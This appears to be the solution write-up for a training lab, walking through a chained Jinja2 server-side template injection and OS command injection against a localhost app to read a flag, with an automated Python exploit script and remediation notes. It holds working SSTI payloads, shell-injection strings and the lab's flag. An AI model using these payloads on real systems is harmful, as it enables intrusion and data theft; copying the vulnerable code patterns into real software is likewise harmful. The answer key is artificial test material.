# SOLUTION -- ID-Networkers Combined Lab 3

> **[!] SPOILER WARNING** -- This document contains the full exploit chain.
> Only read this if you are stuck or have already completed the lab.

---

## Attack Chain Summary

```
┌─────────────────────────────────────────────────────────────────┐
│  Phase 1: SSTI on /profile-greeting                             │
│  ───────────────────────────────────                            │
│  Inject Jinja2 expressions >> Read os.environ                  │
│  >> Discover hidden URL: /internal-debug-7788                  │
│                                                                 │
│                          |                                      │
│                                                                 │
│  Phase 2: Command Injection on /internal-debug-7788             │
│  ──────────────────────────────────────────────────             │
│  Inject shell metacharacters into Ping Utility                  │
│  >> Execute: cat /secret/flag.txt                               │
│  >> Capture flag: IDN{ch41n3d_rc3_sst1_t0_cmd1_m4st3r_0p3r4t0r} │
└─────────────────────────────────────────────────────────────────┘
```

---

## Phase 1 — Server-Side Template Injection (SSTI)

### 1.1 Identify the Vulnerability

Navigate to **http://localhost:8000**. You'll see a "Profile Greeting"
form that accepts template syntax.

**Test for SSTI** — enter the following greeting:

```
{{ 7*7 }}
```

**Expected output:**

```
49
```

If the output is `49` instead of the literal string `{{ 7*7 }}`, the
application is evaluating your input as a Jinja2 template. [OK]

---

### 1.2 Explore the Server Environment

The backend uses `jinja2.Template(user_input).render(name="Operator")`.
This means the template is rendered in a **non-sandboxed** Jinja2
environment, giving us access to Python internals.

#### Approach A — Via `lipsum` (Recommended)

Jinja2 exposes `lipsum` (the `generate_lorem_ipsum` function from
`jinja2.utils`) as a global. Since `jinja2.utils` imports `os`, we can
chain through it:

**Step 1 — Confirm access to `lipsum`:**

```
{{ lipsum.__globals__ }}
```

You should see a large dict containing module-level globals from
`jinja2.utils`, including an `'os'` key.

**Step 2 — Read environment variables:**

```
{{ lipsum.__globals__['os'].environ }}
```

Scroll through the output and look for:

```
'INTERNAL_DEBUG_URL': '/internal-debug-7788'
```

**Step 3 (shortcut) — Read the specific variable:**

```
{{ lipsum.__globals__['os'].environ['INTERNAL_DEBUG_URL'] }}
```

**Output:**

```
/internal-debug-7788
```

#### Approach B — Via `cycler`

```
{{ cycler.__init__.__globals__['os'].environ['INTERNAL_DEBUG_URL'] }}
```

Same result — `cycler` is another Jinja2 built-in global whose class is
defined in `jinja2.utils`.

#### Approach C — Via `self` (TemplateReference)

```
{{ self.__init__.__globals__ }}
```

This gives the globals of `jinja2.runtime`. From there you can look for
import mechanisms, although the `lipsum` path is usually shorter.

#### Approach D — Classic MRO Chain

```
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

Enumerate subclasses to find one (e.g., `os._wrap_close` or
`subprocess.Popen`) that provides OS access. This is more complex but
demonstrates the classic SSTI exploitation technique.

---

### 1.3 Phase 1 Result

You now know the hidden Internal Admin Debug Tool lives at:

```
http://localhost:8000/internal-debug-7788
```

Navigate there to proceed to Phase 2.

---

## Phase 2 — OS Command Injection

### 2.1 Understand the Ping Utility

The debug page presents a "Network Connectivity Tester" that takes a
target IP and runs:

```bash
ping -c 4 <your_input>
```

The backend code is:

```python
cmd = f"ping -c 4 {target}"
output = os.popen(cmd).read()
```

There is **no input sanitisation** — we can inject arbitrary shell
commands using metacharacters.

---

### 2.2 Confirm Command Injection

Enter the following in the target field:

```
8.8.8.8; whoami
```

**Expected output** (after the ping results):

```
root
```

If you see the output of `whoami`, the injection works. [OK]

---

### 2.3 Locate the Flag

We know the flag is in a non-standard directory. Let's find it:

```
8.8.8.8; find / -name "flag.txt" 2>/dev/null
```

**Output:**

```
/secret/flag.txt
```

---

### 2.4 Capture the Flag

```
8.8.8.8; cat /secret/flag.txt
```

**Output:**

```
IDN{ch41n3d_rc3_sst1_t0_cmd1_m4st3r_0p3r4t0r}
```

---

### 2.5 Alternative Injection Syntax

All of these also work:

| Payload | Shell Behavior |
|---------|---------------|
| `8.8.8.8; cat /secret/flag.txt` | Sequential execution (`;`) |
| `8.8.8.8 && cat /secret/flag.txt` | Execute if ping succeeds (`&&`) |
| `8.8.8.8 \| cat /secret/flag.txt` | Pipe ping output; also runs `cat` |
| `\`cat /secret/flag.txt\`` | Command substitution (backticks) |
| `$(cat /secret/flag.txt)` | Command substitution (`$()`) |

---

## Remediation Notes

### Fixing the SSTI (Phase 1)

**Never** pass user input directly to `jinja2.Template()`. Instead:

```python
# SAFE — use a fixed template string with variable substitution
from markupsafe import escape

greeting = f"Hello, {escape(user_input)}!"
```

Or use Jinja2's `SandboxedEnvironment` if dynamic templates are required:

```python
from jinja2.sandbox import SandboxedEnvironment

sandbox = SandboxedEnvironment()
result = sandbox.from_string(user_input).render(name="Operator")
```

### Fixing the Command Injection (Phase 2)

**Never** interpolate user input into shell commands. Use
`subprocess.run()` with a list of arguments and `shell=False`:

```python
import subprocess
import shlex

# SAFE — argument list, no shell interpretation
result = subprocess.run(
    ["ping", "-c", "4", target],
    capture_output=True,
    text=True,
    timeout=30,
)
output = result.stdout
```

Additionally, validate the input against an allowlist (e.g., regex for
valid IP addresses or hostnames).

---

## Full Exploit Script (Automated)

```python
"""Automated exploit for ID-Networkers Combined Lab 3."""
import re
import requests

BASE = "http://localhost:8000"

# ── Phase 1: SSTI to discover hidden URL ──────────────────────
print("[*] Phase 1 — Exploiting SSTI …")
ssti_payload = "{{ lipsum.__globals__['os'].environ['INTERNAL_DEBUG_URL'] }}"
r = requests.post(f"{BASE}/profile-greeting", data={"greeting": ssti_payload})
# Parse rendered output from the response
match = re.search(r"/internal-debug-\d+", r.text)
if match:
    debug_url = match.group(0)
    print(f"[+] Found hidden debug URL: {debug_url}")
else:
    print("[-] SSTI failed — could not find debug URL")
    exit(1)

# ── Phase 2: Command Injection to read the flag ──────────────
print("[*] Phase 2 — Exploiting Command Injection …")
cmdi_payload = "8.8.8.8; cat /secret/flag.txt"
r = requests.post(f"{BASE}{debug_url}", data={"target": cmdi_payload})
match = re.search(r"IDN\{[^}]+\}", r.text)
if match:
    print(f"[+] FLAG: {match.group(0)}")
else:
    print("[-] Command injection failed — could not find flag")
    exit(1)
```

---

<p align="center">
  <b>© 2026 ID-Networkers Training Labs</b><br>
  <i>Combined Lab 3 — The Command Center — SOLUTION</i>
</p>
